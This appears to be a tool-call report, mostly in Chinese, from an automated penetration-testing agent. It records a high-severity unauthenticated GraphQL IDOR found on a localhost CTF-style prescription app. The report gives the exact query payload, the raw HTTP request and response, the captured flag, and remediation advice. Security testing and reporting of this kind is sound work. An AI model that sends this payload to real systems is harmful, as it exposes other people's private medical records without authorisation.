# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: 3MojuXLO208OvMXgvV5EeDMIMzD
- **Identifier**: report_graphql_idor

## Parameters

### Parsed Parameters (YAML)

``````````yaml
evidence: '未认证 POST /graphql 查询 { getPrescriptions(userId: 1) { id userId prescriptionDetails flag } } 返回 HTTP 200 与 admin 全部 89 条处方；id=43 记录 flag 字段为 "flag{35e71c8c-88aa-427c-affe-d1dbd5cdbda9}"。前端页面未暴露该端点，需登录的 /view_prescriptions 与该接口数据一致。'
parameter: user_id (GraphQL query 参数)
payload: '{ getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }'
reproduction: '1) 无任何 Cookie 直接 POST http://127.0.0.1:5003/graphql，Content-Type: application/json；2) body 为 {"query":"{ getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }"}；3) 响应 200 返回全部处方 JSON，其中 id=43 携带 flag。'
request: "POST /graphql HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nContent-Type: application/json\r\n\r\n{\"query\":\"{ getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }\"}"
response: "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\"data\":{\"getPrescriptions\":[..., {\"id\":43,\"userId\":1,\"prescriptionDetails\":\"Prescription 43 for Admin\",\"flag\":\"\\\"flag{35e71c8c-88aa-427c-affe-d1dbd5cdbda9}\\\"\"}, ...]}}"
runtime_id: e119de6d-4522-4e12-b239-d605f5525aca
severity: high
solution: 为 /graphql 端点接入与 REST 路由一致的登录鉴权（GraphQLView 加 login_required 或自定义权限校验）；resolver 中忽略客户端传入的 user_id，强制使用 current_user.id 过滤；生产环境禁用 graphiql=True；避免在处方记录中明文存储 flag 类敏感字段。
summary: GraphQL 端点 /graphql 未做任何鉴权（GraphQLView 未挂 login_required），且 Query.get_prescriptions 的 resolver 直接按客户端传入的 user_id 过滤 Prescription 记录，允许任意未认证用户水平越权读取任意用户（含 admin）的全部处方明细及 flag 敏感字段，构成医疗数据大规模泄露。
target: http://127.0.0.1:5003/graphql
title: GraphQL 未授权处方数据泄露（IDOR/水平越权） / Unauthorized GraphQL prescription data exposure (IDOR)
type: unauth-access
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "6f5518bffb2256d7c83bbccdf34bb93a"
}

OBSERVATIONS:
[risk][HIGH] Unauthorized GraphQL prescription data exposure (IDOR) | URL: 127.0.0.1:5003/graphql | Type: unauth-access


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/38_cybersecurity-risk_report_graphql_idor/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/38_cybersecurity-risk_report_graphql_idor/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/38_cybersecurity-risk_report_graphql_idor/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/38_cybersecurity-risk_report_graphql_idor/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/38_cybersecurity-risk_report_graphql_idor/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/38_cybersecurity-risk_report_graphql_idor/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/38_cybersecurity-risk_report_graphql_idor/manifest.json)
